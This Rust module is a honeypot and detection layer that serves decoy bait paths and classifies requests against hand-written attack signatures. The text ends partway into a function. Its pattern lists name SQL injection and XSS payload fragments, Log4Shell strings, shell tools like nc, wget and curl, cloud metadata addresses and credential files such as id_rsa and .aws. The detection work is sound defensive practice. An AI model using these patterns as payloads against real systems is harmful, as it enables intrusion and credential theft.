//! Deterministic detection: tripwire paths (bait nobody legitimate requests)
//! and attack signatures. No ML, and no regex engine — the matchers below are
//! plain linear scans, so they can't be made to backtrack.

use crate::config::Config;

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Decoy {
    Env, Git, Aws, AppConfig, WpConfig, PhpInfo, Admin, OpenApi, McpManifest, Mcp, Actuator, Sql, Internal, Htpasswd,
}

impl Decoy {
    pub fn name(&self) -> &'static str {
        match self {
            Decoy::Env => "env", Decoy::Git => "git", Decoy::Aws => "aws", Decoy::AppConfig => "config",
            Decoy::WpConfig => "wpconfig", Decoy::PhpInfo => "phpinfo", Decoy::Admin => "admin",
            Decoy::OpenApi => "openapi", Decoy::McpManifest => "mcp_manifest", Decoy::Mcp => "mcp",
            Decoy::Actuator => "actuator", Decoy::Sql => "sql", Decoy::Internal => "internal", Decoy::Htpasswd => "htpasswd",
        }
    }
    fn parse(s: &str) -> Option<Decoy> {
        Some(match s {
            "env" => Decoy::Env, "git" => Decoy::Git, "aws" => Decoy::Aws, "config" => Decoy::AppConfig,
            "wpconfig" => Decoy::WpConfig, "phpinfo" => Decoy::PhpInfo, "admin" => Decoy::Admin,
            "openapi" => Decoy::OpenApi, "mcp" => Decoy::Mcp, "mcp_manifest" => Decoy::McpManifest,
            "actuator" => Decoy::Actuator, "sql" => Decoy::Sql, "internal" => Decoy::Internal, "htpasswd" => Decoy::Htpasswd,
            _ => return None,
        })
    }
}

/// The technology the protected app is built with. Bait that belongs to a
/// different technology is never served (a Node app answering /wp-login.php
/// is an instant giveaway); it still flags whoever asks for it.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Stack {
    Generic, Node, Php, WordPress, Laravel, Java, Python, Ruby, DotNet,
}

impl Stack {
    pub fn parse(s: &str) -> Option<Stack> {
        Some(match s {
            "generic" => Stack::Generic, "node" => Stack::Node, "php" => Stack::Php, "wordpress" => Stack::WordPress,
            "laravel" => Stack::Laravel, "java" => Stack::Java, "python" => Stack::Python, "ruby" => Stack::Ruby,
            "dotnet" => Stack::DotNet,
            _ => return None,
        })
    }
    pub fn name(&self) -> &'static str {
        match self {
            Stack::Generic => "generic", Stack::Node => "node", Stack::Php => "php", Stack::WordPress => "wordpress",
            Stack::Laravel => "laravel", Stack::Java => "java", Stack::Python => "python", Stack::Ruby => "ruby",
            Stack::DotNet => "dotnet",
        }
    }

    /// Guess the stack from the app's own response headers and home page.
    pub fn detect(headers: &[(String, String)], body: &str) -> Stack {
        let h = |name: &str| headers.iter().filter(|(k, _)| k.eq_ignore_ascii_case(name)).map(|(_, v)| v.to_ascii_lowercase()).collect::<Vec<_>>().join("; ");
        let (powered, server, cookies, body) = (h("x-powered-by"), h("server"), h("set-cookie"), body.to_ascii_lowercase());
        let has = |hay: &str, needles: &[&str]| needles.iter().any(|n| hay.contains(n));
        if has(&body, &["/wp-content/", "/wp-includes/"]) || has(&cookies, &["wordpress_", "wp-settings"]) || has(&h("link"), &["wp-json"]) {
            Stack::WordPress
        } else if has(&cookies, &["laravel_session", "xsrf-token"]) {
            Stack::Laravel
        } else if has(&powered, &["express", "next.js", "nuxt", "nestjs"]) || has(&cookies, &["connect.sid"]) || has(&body, &["/_next/static", "__next_data__", "/_nuxt/"]) {
            Stack::Node
        } else if has(&powered, &["asp.net"]) || has(&server, &["kestrel", "microsoft-iis"]) || has(&cookies, &[".aspnetcore", "asp.net_sessionid"]) {
            Stack::DotNet
        } else if has(&cookies, &["jsessionid"]) || has(&powered, &["servlet", "jsp"]) || has(&server, &["jetty", "tomcat", "undertow"]) {
            Stack::Java
        } else if has(&server, &["gunicorn", "uvicorn", "werkzeug", "waitress", "python", "daphne", "hypercorn"]) || has(&cookies, &["csrftoken", "sessionid="]) {
            Stack::Python
        } else if has(&powered, &["phusion", "passenger"]) || has(&server, &["puma", "unicorn", "webrick"]) || has(&cookies, &["_session="]) || has(&h("x-runtime"), &["0", "1", "2", "3", "4", "5", "6", "7", "8", "9"]) {
            Stack::Ruby
        } else if has(&powered, &["php"]) || has(&cookies, &["phpsessid"]) {
            Stack::Php
        } else {
            Stack::Generic
        }
    }
}

#[derive(Debug, Clone)]
enum Rule {
    Exact(String),
    Prefix(String),
    Suffix(String),
}

/// Where a piece of bait may be served.
#[derive(Debug, Clone, Copy)]
enum Fit {
    /// plausible on any stack
    Any,
    /// served only on these stacks; elsewhere it flags the client and the app answers
    Only(&'static [Stack]),
    /// never served (flag only) — and on these stacks the path is real, so not bait at all
    FlagOnlyUnlessReal(&'static [Stack]),
}

#[derive(Debug, Clone)]
pub struct Tripwires {
    rules: Vec<(Rule, Decoy, Fit)>,
}

const PHP_FAMILY: &[Stack] = &[Stack::Php, Stack::WordPress, Stack::Laravel];

const ENV_PATHS: &[&str] = &[
    "/.env", "/.env.local", "/.env.production", "/.env.prod", "/.env.dev", "/.env.development",
    "/.env.staging", "/.env.bak", "/.env.backup", "/.env.old", "/.env.save", "/.env.orig", "/.env~",
];
const WP_PATHS: &[&str] = &[
    "/wp-config.php.bak", "/wp-config.php~", "/wp-config.php.save", "/wp-config.php.old", "/wp-config.bak", "/wp-config.txt",
];
const PHPINFO_PATHS: &[&str] = &["/phpinfo.php", "/info.php", "/php_info.php", "/phpinfo", "/_profiler/phpinfo"];
const SQL_PATHS: &[&str] = &["/backup.sql", "/db.sql", "/dump.sql", "/database.sql", "/data.sql", "/backup/db.sql"];

/// The default built-in set. `/admin` is deliberately NOT included because
/// real apps often use it — add it via `extra_tripwires` if yours doesn't.
fn builtin(lure: &str) -> Vec<(Rule, Decoy, Fit)> {
    let mut v: Vec<(Rule, Decoy, Fit)> = Vec::new();
    let mut exact = |paths: &[&str], d: Decoy, f: Fit| v.extend(paths.iter().map(|p| (Rule::Exact(p.to_string()), d, f)));
    exact(ENV_PATHS, Decoy::Env, Fit::Any);
    exact(&["/config.json", "/config/config.json", "/secrets.json", "/credentials.json", "/.docker/config.json"], Decoy::AppConfig, Fit::Any);
    exact(&["/appsettings.json", "/appsettings.production.json"], Decoy::AppConfig, Fit::Only(&[Stack::DotNet]));
    exact(&["/application.yml", "/application.properties"], Decoy::AppConfig, Fit::Only(&[Stack::Java]));
    exact(&["/config.yml", "/config.yaml"], Decoy::AppConfig, Fit::Only(&[Stack::Ruby, Stack::Python, Stack::Node]));
    exact(&["/.npmrc"], Decoy::AppConfig, Fit::Only(&[Stack::Node]));
    exact(&["/.pypirc"], Decoy::AppConfig, Fit::Only(&[Stack::Python]));
    exact(WP_PATHS, Decoy::WpConfig, Fit::Only(&[Stack::WordPress]));
    exact(&["/config.php.bak", "/configuration.php.bak"], Decoy::WpConfig, Fit::Only(PHP_FAMILY));
    exact(PHPINFO_PATHS, Decoy::PhpInfo, Fit::Only(PHP_FAMILY));
    // On a real WordPress site these are the real login; anywhere else nobody should ask for them.
    exact(&["/wp-login.php", "/xmlrpc.php"], Decoy::Admin, Fit::FlagOnlyUnlessReal(&[Stack::WordPress]));
    exact(&["/pma", "/adminer.php"], Decoy::Admin, Fit::Only(PHP_FAMILY));
    exact(&["/swagger.json", "/api/swagger.json", "/swagger/v1/swagger.json", "/api-docs.json", "/api/v1/swagger.json"], Decoy::OpenApi, Fit::Any);
    exact(&["/v2/api-docs", "/v3/api-docs"], Decoy::OpenApi, Fit::Only(&[Stack::Java]));
    exact(&["/.well-known/mcp.json", "/.well-known/mcp"], Decoy::McpManifest, Fit::Any);
    exact(SQL_PATHS, Decoy::Sql, Fit::Any);
    exact(&["/.htpasswd"], Decoy::Htpasswd, Fit::Any);
    v.push((Rule::Suffix("/.env".into()), Decoy::Env, Fit::Any));
    v.push((Rule::Prefix("/.git".into()), Decoy::Git, Fit::Any));
    v.push((Rule::Prefix("/.aws".into()), Decoy::Aws, Fit::Any));
    v.push((Rule::Prefix("/wp-admin".into()), Decoy::Admin, Fit::FlagOnlyUnlessReal(&[Stack::WordPress])));
    v.push((Rule::Prefix("/phpmyadmin".into()), Decoy::Admin, Fit::Only(PHP_FAMILY)));
    v.push((Rule::Prefix("/adminer".into()), Decoy::Admin, Fit::Only(PHP_FAMILY)));
    v.push((Rule::Prefix(format!("{lure}/mcp")), Decoy::Mcp, Fit::Any));
    v.push((Rule::Prefix("/actuator".into()), Decoy::Actuator, Fit::Only(&[Stack::Java])));
    v.push((Rule::Suffix(".sql".into()), Decoy::Sql, Fit::Any));
    v.push((Rule::Prefix(lure.to_string()), Decoy::Internal, Fit::Any));
    if lure != "/_internal" {
        v.push((Rule::Prefix("/_internal".into()), Decoy::Internal, Fit::Any)); // the classic path stays bait too
    }
    v
}

impl Tripwires {
    pub fn build(cfg: &Config, app_disabled: &[String]) -> Result<Tripwires, String> {
        let mut rules = builtin(&cfg.lure_prefix);
        for t in &cfg.extra_tripwires {
            let d = Decoy::parse(&t.decoy).ok_or_else(|| format!("extra_tripwires: unknown decoy type `{}`", t.decoy))?;
            let p = normalize(&t.path);
            rules.insert(0, (if t.prefix { Rule::Prefix(p) } else { Rule::Exact(p) }, d, Fit::Any)); // user rules win
        }
        let disabled: Vec<String> = cfg.disable_tripwires.iter().chain(app_disabled).map(|s| normalize(s.trim_end_matches('*'))).collect();
        rules.retain(|(r, _, _)| {
            let key = match r { Rule::Exact(s) | Rule::Prefix(s) | Rule::Suffix(s) => s };
            !disabled.iter().any(|d| d == key)
        });
        Ok(Tripwires { rules })
    }

    /// Is this path bait on an app built with `stack`? Returns the decoy and
    /// whether to serve it (`true`) or only flag the client (`false`).
    pub fn matches(&self, path: &str, stack: Stack) -> Option<(Decoy, bool)> {
        for (r, d, fit) in &self.rules {
            let hit = match r {
                Rule::Exact(s) => path == s,
                Rule::Prefix(s) => path == s || (path.starts_with(s.as_str()) && path.as_bytes().get(s.len()) == Some(&b'/')),
                Rule::Suffix(s) => path.ends_with(s.as_str()),
            };
            if hit {
                return match fit {
                    Fit::Any => Some((*d, true)),
                    Fit::Only(list) => Some((*d, list.contains(&stack))),
                    Fit::FlagOnlyUnlessReal(real) => if real.contains(&stack) { None } else { Some((*d, false)) },
                };
            }
        }
        None
    }

    pub fn describe(&self, stack: Stack) -> Vec<String> {
        self.rules.iter().filter_map(|(r, d, fit)| {
            let p = match r {
                Rule::Exact(s) => s.clone(),
                Rule::Prefix(s) => format!("{s}*"),
                Rule::Suffix(s) => format!("*{s}"),
            };
            let what = match fit {
                Fit::Any => d.name().to_string(),
                Fit::Only(l) if l.contains(&stack) => d.name().to_string(),
                Fit::FlagOnlyUnlessReal(real) if real.contains(&stack) => return None,
                _ => "flag only (the app answers)".to_string(),
            };
            Some(format!("{p:<40} -> {what}"))
        }).collect()
    }
}

/// Lowercase, percent-decode, collapse `//`, drop trailing `/`.
pub fn normalize(path: &str) -> String {
    let decoded = percent_decode(path);
    let mut out = String::with_capacity(decoded.len());
    let mut prev_slash = false;
    for ch in decoded.chars() {
        if ch == '/' || ch == '\\' {
            if !prev_slash {
                out.push('/');
            }
            prev_slash = true;
        } else {
            prev_slash = false;
            out.extend(ch.to_lowercase());
        }
    }
    while out.len() > 1 && out.ends_with('/') {
        out.pop();
    }
    if out.is_empty() { "/".into() } else { out }
}

/// Percent-decode twice, to catch double-encoding like %252e.
pub fn percent_decode(s: &str) -> String {
    fn once(s: &str) -> String {
        let b = s.as_bytes();
        let mut out = Vec::with_capacity(b.len());
        let mut i = 0;
        while i < b.len() {
            if b[i] == b'%' && i + 2 < b.len() {
                let hx = |c: u8| (c as char).to_digit(16);
                if let (Some(a), Some(c)) = (hx(b[i + 1]), hx(b[i + 2])) {
                    out.push((a * 16 + c) as u8);
                    i += 3;
                    continue;
                }
            }
            out.push(if b[i] == b'+' { b' ' } else { b[i] });
            i += 1;
        }
        String::from_utf8_lossy(&out).into_owned()
    }
    once(&once(s))
}

// ---------- attack signatures ----------
fn ws(b: &[u8], mut i: usize) -> usize {
    while i < b.len() && b[i].is_ascii_whitespace() {
        i += 1;
    }
    i
}
fn digits(b: &[u8], i: usize) -> Option<usize> {
    let mut j = i;
    while j < b.len() && b[j].is_ascii_digit() {
        j += 1;
    }
    (j > i).then_some(j)
}
fn lit(b: &[u8], i: usize, s: &str) -> Option<usize> {
    b.get(i..i + s.len()).filter(|x| *x == s.as_bytes()).map(|_| i + s.len())
}
fn opt(b: &[u8], i: usize, c: u8) -> usize {
    if b.get(i) == Some(&c) { i + 1 } else { i }
}
fn word_end(b: &[u8], i: usize) -> bool {
    !b.get(i).map(|c| c.is_ascii_alphanumeric() || *c == b'_').unwrap_or(false)
}
fn word_start(b: &[u8], i: usize) -> bool {
    i == 0 || !(b[i - 1].is_ascii_alphanumeric() || b[i - 1] == b'_')
}
/// Every position right after an occurrence of `needle`.
fn after<'a>(t: &'a str, needle: &'a str) -> impl Iterator<Item = usize> + 'a {
    t.match_indices(needle).map(move |(i, _)| i + needle.len())
}
/// `i`, moved back to the start of the character it falls in.
fn floor(t: &str, mut i: usize) -> usize {
    i = i.min(t.len());
    while !t.is_char_boundary(i) {
        i -= 1;
    }
    i
}
fn any(t: &str, needles: &[&str]) -> bool {
    needles.iter().any(|n| t.contains(n))
}

/// How sure a signature is. `Strong`: never seen in normal traffic, acted on at
/// once. `Weak`: also turns up in ordinary text (a search for "<script> tag",
/// an article about SQL in a JSON body), so the request goes through untouched
/// and only a second weak hit from the same client counts.
#[derive(Clone, Copy, Debug, PartialEq)]
pub enum Tier {
    Strong,
    Weak,
}

/// SQL injection: (name-level) strong patterns need SQL syntax, not just words.
fn sqli(t: &str) -> Option<Tier> {
    let b = t.as_bytes();
    // union [ws | /*comment*/]+ [all] select
    for mut i in after(t, "union") {
        let start = i;
        loop {
            let j = ws(b, i);
            let j = match lit(b, j, "/*") {
                Some(k) => t[k..].find("*/").map(|e| k + e + 2).unwrap_or(b.len()),
                None => j,
            };
            if j == i { break }
            i = j;
        }
        if i == start { continue }
        if let Some(k) = lit(b, i, "all") {
            let k2 = ws(b, k);
            if k2 > k { i = k2 }
        }
        if let Some(k) = lit(b, i, "select") {
            // "union all vs union select" is a question; a payload goes on: select 1, null, a column...
            let k = ws(b, k);
            if b.get(k).is_some_and(|c| c.is_ascii_digit() || matches!(c, b'n' | b'@' | b'(' | b'*' | b'c' | b'p' | b'u' | b'v' | b'0'))
                && !t[k..].starts_with("name") {
                return Some(Tier::Strong);
            }
            return Some(Tier::Weak);
        }
    }
    // sleep(5)
    for (p, _) in t.match_indices("sleep(") {
        if word_start(b, p) {
            if let Some(j) = digits(b, ws(b, p + 6)) {
                if b.get(ws(b, j)) == Some(&b')') { return Some(Tier::Strong) }
            }
        }
    }
    if any(t, &["benchmark(", "pg_sleep(", "information_schema.", "extractvalue(", "updatexml(", "@@version", "convert(int", "0x7e", "load_file(", "into outfile", "xp_cmdshell"]) {
        return Some(Tier::Strong);
    }
    for i in after(t, "waitfor") {
        let j = ws(b, i);
        if j > i && lit(b, j, "delay").is_some() { return Some(Tier::Strong) }
    }
    // a quote closed early, then a comment or a statement: admin'--   1');drop table
    for i in after(t, "'") {
        let j = ws(b, opt(b, i, b')'));
        if lit(b, j, "--").is_some() || lit(b, j, "#").is_some() || lit(b, j, "/*").is_some() {
            return Some(Tier::Strong);
        }
        if let Some(k) = lit(b, j, ";") {
            let k = ws(b, k);
            if ["drop", "select", "insert", "update", "delete", "exec", "shutdown"].iter().any(|w| lit(b, k, w).is_some()) {
                return Some(Tier::Strong);
            }
        }
        // ' or '1'='1   ' and 1=1   ' or true
        for w in ["or", "and"] {
            if let Some(j2) = lit(b, j, w) {
                if !word_end(b, j2) { continue }
                let k = opt(b, ws(b, j2), b'\'');
                if let Some(k) = digits(b, k) {
                    let k = ws(b, opt(b, k, b'\''));
                    if b.get(k) == Some(&b'=') && digits(b, opt(b, ws(b, k + 1), b'\'')).is_some() {
                        return Some(Tier::Strong);
                    }
                }
                if lit(b, ws(b, j2), "true").is_some() || lit(b, ws(b, j2), "sleep(").is_some() {
                    return Some(Tier::Strong);
                }
            }
        }
    }
    // 1 or 1=1 (no quote): a digit before it makes it a payload; on its own it's a phrase
    for (p, _) in t.match_indices("or") {
        if !word_start(b, p) { continue }
        let j = ws(b, p + 2);
        if j == p + 2 { continue }
        let mut k = j;
        let Some(d) = digits(b, k) else { continue };
        k = ws(b, d);
        if b.get(k) != Some(&b'=') { continue }
        if digits(b, ws(b, k + 1)).is_none() { continue }
        let before = t[..p].trim_end();
        let after_eq = ws(b, digits(b, ws(b, k + 1)).unwrap_or(k));
        let comment = lit(b, after_eq, "--").is_some() || lit(b, after_eq, "#").is_some();
        if before.ends_with(|c: char| c.is_ascii_digit() || c == ')') && (before.ends_with("=1") || before.ends_with('=') || before.len() < 24 || comment) {
            return Some(Tier::Strong);
        }
        return Some(Tier::Weak);
    }
    // 1 or true--   -1 or 2+1-1=2
    if after(t, " or ").any(|i| lit(b, i, "true--").is_some() || lit(b, i, "true #").is_some()) { return Some(Tier::Strong) }
    None
}

fn xss(t: &str) -> Option<Tier> {
    let b = t.as_bytes();
    // a real tag with an event handler: <img src=x onerror=...>, <details open ontoggle=...>
    for (p, _) in t.match_indices('<') {
        let name_end = (p + 1..b.len()).find(|&i| !b[i].is_ascii_alphanumeric()).unwrap_or(b.len());
        if name_end == p + 1 { continue }
        let tag_end = t[p..].find('>').map(|e| p + e).unwrap_or_else(|| floor(t, p + 400));
        let tag = &t[p..tag_end];
        let tb = tag.as_bytes();
        for (q, _) in tag.match_indices("on") {
            if q == 0 || !(tb[q - 1].is_ascii_whitespace() || tb[q - 1] == b'/' || tb[q - 1] == b'"' || tb[q - 1] == b'\'') { continue }
            let mut j = q + 2;
            while j < tb.len() && tb[j].is_ascii_alphabetic() { j += 1 }
            if j > q + 3 && tb.get(ws(tb, j)) == Some(&b'=') { return Some(Tier::Strong) }
        }
        let name = &t[p + 1..name_end];
        if matches!(name, "script" | "iframe" | "object" | "embed") && (tag.contains("src") || t[p..].contains("</") || tag.contains("srcdoc")) {
            return Some(Tier::Strong);
        }
    }
    // javascript:<call>( — but not javascript:void(0)
    for i in after(t, "javascript:") {
        let j = ws(b, i);
        let k = (j..b.len()).find(|&x| !(b[x].is_ascii_alphanumeric() || b[x] == b'.' || b[x] == b'_')).unwrap_or(b.len());
        if k > j && b.get(k) == Some(&b'(') && &t[j..k] != "void" { return Some(Tier::Strong) }
    }
    if any(t, &["jav&#", "&#106;", "&#x6a;", "&lt;script"]) && any(t, &["alert", "eval(", "document."]) { return Some(Tier::Strong) }
    if any(t, &["<script", "onerror=", "onload="]) || (t.contains("javascript:") && !t.contains("javascript:void") && !t.contains("javascript: void")) {
        return Some(Tier::Weak);
    }
    None
}

fn log4shell(t: &str) -> bool {
    let b = t.as_bytes();
    after(t, "${").any(|i| {
        let j = ws(b, i);
        ["jndi", "${", "lower:", "upper:", "env:", "::-", "sys:", "date:"].iter().any(|k| lit(b, j, k).is_some())
    })
}

const COMMANDS: &[&str] = &["cat", "id", "whoami", "uname", "wget", "curl", "bash", "sh", "nc", "ncat", "ping", "nslookup", "dig", "sleep",
    "ls", "pwd", "ifconfig", "powershell", "cmd", "python", "python3", "perl", "busybox", "echo", "rm"];

fn cmd_injection(t: &str) -> Option<Tier> {
    let b = t.as_bytes();
    for (i, c) in b.iter().enumerate() {
        if matches!(c, b';' | b'&' | b'|' | b'`' | b'\n') {
            let j = ws(b, opt(b, opt(b, i + 1, b'&'), b'|'));
            for w in COMMANDS {
                if let Some(k) = lit(b, j, w) {
                    if !word_end(b, k) { continue }
                    // a command at the end, or followed by a path, URL, flag or $IFS: that's a shell line
                    let k2 = ws(b, k);
                    let shellish = k2 >= b.len() || matches!(b[k2], b'/' | b'-' | b'$' | b'`' | b';' | b'|' | b'&' | b'\n' | b'>' | b'<')
                        || t[k2..].starts_with("http") || t[k2..].starts_with("x.") || t[k2..].starts_with("127.") || b[k2].is_ascii_digit();
                    if shellish && (k2 >= b.len() || b[k] != b' ' || k2 > k) { return Some(Tier::Strong) }
                    if *c != b'&' { return Some(Tier::Weak) }
                }
            }
        }
    }
    if after(t, "$(").any(|i| {
        let j = ws(b, i);
        COMMANDS.iter().any(|w| lit(b, j, w).is_some_and(|k| word_end(b, k)))
    }) {
        return Some(Tier::Strong);
    }
    if t.contains("${ifs}") { return Some(Tier::Strong) }
    None
}

fn ssti(t: &str) -> bool {
    let b = t.as_bytes();
    // {{7*7}}  ${7*7}  #{7*7}  *{7*7}  <%= 7*7
    let mul = |i: usize| -> Option<usize> {
        let j = digits(b, ws(b, i))?;
        let j = ws(b, j);
        if b.get(j) != Some(&b'*') { return None }
        Some(ws(b, digits(b, ws(b, j + 1))?))
    };
    if after(t, "{{").any(|i| mul(i).map(|j| lit(b, j, "}}").is_some()).unwrap_or(false)) { return true }
    if ["${", "#{", "*{", "@{"].iter().any(|o| after(t, o).any(|i| mul(i).map(|j| b.get(j) == Some(&b'}')).unwrap_or(false))) { return true }
    if after(t, "<%=").any(|i| mul(i).is_some()) { return true }
    // template internals
    after(t, "{{").any(|i| {
        let inner = &t[i..t[i..].find("}}").map(|e| i + e).unwrap_or_else(|| floor(t, i + 200))];
        any(inner, &["__class__", "__globals__", "__subclasses__", "__builtins__", "config.", "self.", "request.application", "cycler", "lipsum", "joiner", "namespace."])
    })
}

/// URL values that reach the cloud metadata service or a local protocol.
fn ssrf(t: &str) -> bool {
    any(t, &["169.254.169.254", "metadata.google.internal", "100.100.100.200", "2852039166", "0xa9fea9fe", "0xa9.0xfe.0xa9.0xfe", "0251.0376.0251.0376",
        "a9fe:a9fe", "fd00:ec2::254", "169.254.170.2", "metadata.azure.com", "gopher://", "dict://", "ldap://127", "jar:http"])
        || after(t, "=").any(|i| t[i..].trim_start().starts_with("file://"))
}

fn rfi(t: &str) -> bool {
    let b = t.as_bytes();
    // PHP stream wrappers anywhere; remote URLs only for .php targets (other apps take redirect URLs)
    if any(t, &["php://filter", "php://input", "phar://", "expect://", "data://text/plain;base64", "zip://"]) { return true }
    t.contains(".php") && after(t, "=").any(|i| {
        let j = ws(b, i);
        ["http://", "https://", "ftp://"].iter().any(|s| lit(b, j, s).is_some())
    })
}

/// Exploits of specific frameworks and serialisation formats.
fn framework(t: &str) -> Option<&'static str> {
    if any(t, &["class.module.classloader", "class.classloader"]) { return Some("spring4shell") }
    if any(t, &["#_memberaccess", "@ognl", "#context[", "ognlcontext", "%{(#", "${(#"]) { return Some("ognl") }
    if any(t, &["invokefunction", "\\think\\app", "think\\app", "call_user_func_array"]) { return Some("thinkphp") }
    if any(t, &["ro0ab", "aced0005", "aaeaaad/////", "rqqaaaavaaaaaq", "java.lang.runtime"]) { return Some("deserialization") }
    let b = t.as_bytes();
    // PHP object: O:8:"stdClass":
    if after(t, "o:").any(|i| digits(b, i).is_some_and(|j| lit(b, j, ":\"").is_some())) { return Some("deserialization") }
    if t.contains("<!entity") && any(t, &["system", "public"]) { return Some("xxe") }
    if any(t, &["__proto__", "constructor[prototype]", "constructor.prototype", "\"constructor\":{\"prototype\""]) { return Some("prototype_pollution") }
    // NoSQL operators where a value should be: user[$ne]=  {"$ne":
    for op in ["$ne", "$gt", "$gte", "$lt", "$regex", "$where", "$exists", "$nin", "$in"] {
        if t.contains(&format!("[{op}]")) || t.contains(&format!("{{\"{op}\"")) || t.contains(&format!("{{ \"{op}\"")) { return Some("nosql_injection") }
    }
    if t.contains("() {") && any(t, &[":;", ": ;"]) { return Some("shellshock") }
    None
}

const SCANNERS: &[&str] = &[
    "sqlmap", "nikto", "nuclei", "masscan", "zgrab", "gobuster", "ffuf", "fuzz faster u fool", "dirbuster", "dirsearch", "wpscan",
    "feroxbuster", "acunetix", "nessus", "openvas", "w3af", "arachni", "projectdiscovery", "katana/", "strix", "artex", "commix", "xsstrike", "dalfox",
];

/// Name and certainty of the first signature in a request. `target` is the
/// decoded path and query; `body` the decoded body text (`form`: an
/// urlencoded form, which is read like a query string; any other body is
/// prose-like, so word-only matches there count as weak).
pub fn classify(target: &str, body: &str, form: bool, ua: &str) -> Option<(&'static str, Tier)> {
    let ual = ua.to_ascii_lowercase();
    if SCANNERS.iter().any(|s| ual.contains(s)) {
        return Some(("scanner_user_agent", Tier::Strong));
    }
    if let Some(hit) = classify_text(&target.to_ascii_lowercase(), true) {
        return Some(hit);
    }
    if body.is_empty() {
        return None;
    }
    let (name, tier) = classify_text(&body.to_ascii_lowercase(), false)?;
    // in a JSON or text body, words alone can be someone writing about security
    let certain = matches!(name, "log4shell" | "ssrf" | "deserialization" | "xxe" | "prototype_pollution" | "nosql_injection" | "spring4shell" | "ognl" | "thinkphp" | "shellshock" | "ssti" | "rfi");
    Some((name, if form || certain { tier } else { Tier::Weak }))
}

fn classify_text(t: &str, in_url: bool) -> Option<(&'static str, Tier)> {
    let strong = |n| Some((n, Tier::Strong));
    if let Some(f) = framework(t) { return strong(f) }
    if log4shell(t) { return strong("log4shell") }
    // ../../ or ../ toward a system directory; a single ../ is how people write relative paths
    if any(t, &["../../", "..\\..\\", "../..\\", "..\\../", "....//"]) { return strong("path_traversal") }
    if any(t, &["/etc/passwd", "/etc/shadow", "/etc/hosts", "/proc/self/", "win.ini", "boot.ini", "/windows/system32"]) { return strong("sensitive_file") }
    if any(t, &["../", "..\\"]) {
        let sys = ["etc/", "windows", "proc/", "var/", "usr/", "root/", "home/", "boot", "web.config", ".env", "app/", "config"];
        if t.match_indices("..").any(|(i, _)| sys.iter().any(|s| t[i..].get(3..).is_some_and(|r| r.starts_with(s)))) { return strong("path_traversal") }
        return Some(("path_traversal", Tier::Weak));
    }
    if ssrf(t) { return strong("ssrf") }
    if rfi(t) { return strong("rfi") }
    if ssti(t) { return strong("ssti") }
    // CR/LF in a URL that starts a new header line
    if in_url {
        let b = t.as_bytes();
        for (i, _) in t.match_indices('\n') {
            let j = i + 1;
            let k = (j..b.len()).find(|&x| !(b[x].is_ascii_alphanumeric() || b[x] == b'-')).unwrap_or(b.len());
            if k > j + 2 && b.get(k) == Some(&b':') { return strong("crlf_injection") }
        }
    }
    let mut weak = None;
    for (name, r) in [("sqli", sqli(t)), ("xss", xss(t)), ("cmd_injection", cmd_injection(t))] {
        match r {
            Some(Tier::Strong) => return strong(name),
            Some(Tier::Weak) if weak.is_none() => weak = Some((name, Tier::Weak)),
            _ => {}
        }
    }
    if weak.is_none() && any(t, &["__schema", "__type(name"]) { weak = Some(("graphql_introspection", Tier::Weak)) }
    weak
}

/// Header values attackers use as a payload carrier (User-Agent, Referer,
/// X-Api-Version...): only the unambiguous checks.
pub fn header_signature(headers: &[(String, String)]) -> Option<&'static str> {
    for (k, v) in headers {
        let kl = k.to_ascii_lowercase();
        if kl == "x-middleware-subrequest" {
            return Some("nextjs_middleware_bypass");
        }
        if matches!(kl.as_str(), "cookie" | "authorization") {
            continue;
        }
        let vl = v.to_ascii_lowercase();
        if log4shell(&vl) { return Some("log4shell") }
        if vl.contains("() {") && (vl.contains(":;") || vl.contains(": ;")) { return Some("shellshock") }
    }
    None
}

/// Paths only someone hunting for weaknesses asks for. Asking is only
/// suspicious when the app doesn't have the thing (it answers 403/404): then the
/// client is guessing. Strong: server internals and leftovers no visitor or
/// crawler wants. Weak: admin areas and project files a curious person might try.
pub fn probe(path: &str) -> Option<Tier> {
    let p = path.split('?').next().unwrap_or("").to_ascii_lowercase();
    const STRONG: &[&str] = &["/server-status", "/server-info", "/.ds_store", "/web.config", "/.htaccess", "/.svn/", "/.hg/", "/.bzr/", "/cvs/",
        "/docker-compose.yml", "/docker-compose.yaml", "/dockerfile", "/.dockerenv", "/.vscode/", "/.idea/", "/config/database.yml",
        "/config/secrets.yml", "/config/master.key", "/storage/logs/", "/debug/default/view", "/_profiler", "/telescope/", "/vendor/phpunit/",
        "/cgi-bin/", "/hnap1", "/boaform/", "/owa/", "/ecp/", "/remote/fgt_lang", "/id_rsa", "/id_dsa", "/id_ecdsa", "/id_ed25519", "/.ssh/",
        "/.bash_history", "/.mysql_history", "/.kube/", "/.docker/config.json", "/solr/admin", "/jenkins/script", "/script", "/manager/html",
        "/jmx-console", "/web-console", "/invoker/", "/axis2/", "/.circleci/", "/.travis.yml", "/.gitlab-ci.yml", "/.ftpconfig", "/sftp-config.json",
        "/.well-known/security.txt.bak", "/wp-content/debug.log", "/elmah.axd", "/trace.axd", "/console/login", "/druid/index.html", "/nacos/",
        "/geoserver/", "/developmentserver/", "/autodiscover/autodiscover.xml", "/sslvpn", "/dana-na/", "/global-protect/", "/+cscoe+/", "/vpn/"];
    if STRONG.iter().any(|s| p == s.trim_end_matches('/') || p.starts_with(s)) {
        return Some(Tier::Strong);
    }
    let file = p.rsplit('/').next().unwrap_or("");
    let archive = [".zip", ".tar", ".tar.gz", ".tgz", ".rar", ".7z", ".gz", ".bz2", ".war", ".jar"].iter().any(|e| file.ends_with(e));
    if archive && ["backup", "dump", "db", "site", "www", "web", "old", "src", "source", "html", "public", "data", "database", "files"].iter().any(|w| file.contains(w)) {
        return Some(Tier::Strong);
    }
    if [".bak", ".old", ".orig", ".swp", ".save", ".backup", ".tmp", "~"].iter().any(|e| file.ends_with(e)) || file.ends_with(".kdbx") || file.ends_with(".pem") || file.ends_with(".key") {
        return Some(Tier::Strong);
    }
    const WEAK: &[&str] = &["/admin", "/administrator", "/console", "/phpmyadmin", "/pma", "/myadmin", "/mysql", "/adminer", "/manager", "/panel",
        "/cpanel", "/webadmin", "/graphiql", "/mcp", "/package.json", "/composer.json", "/composer.lock", "/yarn.lock", "/package-lock.json", "/.well-known/mcp"];
    if WEAK.iter().any(|s| p == *s || p.starts_with(&format!("{s}/")) || p.starts_with(&format!("{s}.")) || p.starts_with(&format!("{s}?"))) {
        return Some(Tier::Weak);
    }
    None
}

/// Name of the first signature matching the request (either tier).
pub fn signature(target: &str, ua: &str) -> Option<&'static str> {
